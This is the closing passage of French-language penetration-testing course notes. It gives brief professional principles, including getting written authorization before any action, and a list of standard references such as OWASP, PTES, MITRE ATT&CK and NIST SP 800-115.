**Reconnaissance > Exploitation** / Plus tu connais ta cible, moins tu galères

**Documentation continue > Documentation a posteriori** / Note pendant, pas après

**Légalité avant tout** / Aucune action sans autorisation écrite

**Communication > Technique pure** / Un bon rapport vaut une bonne exploitation

---

## Références

- **OWASP Web Security Testing Guide v4.2** : https://owasp.org/www-project-web-security-testing-guide/
- **PTES (Penetration Testing Execution Standard)** : http://www.pentest-standard.org/
- **MITRE ATT&CK Framework** : https://attack.mitre.org/
- **NIST SP 800-115** : Technical Guide to Information Security Testing
- **ISO/IEC 27001:2022** : Requirements pour SMSI
- **PortSwigger Web Security Academy** : https://portswigger.net/web-security
- **HackTricks** : https://book.hacktricks.xyz/
- **PayloadsAllTheThings** : https://github.com/swisskyrepo/PayloadsAllTheThings

---

*Notes de formation / Jedha Cybersécurité / Fullstack RNCP Niveau 6.*
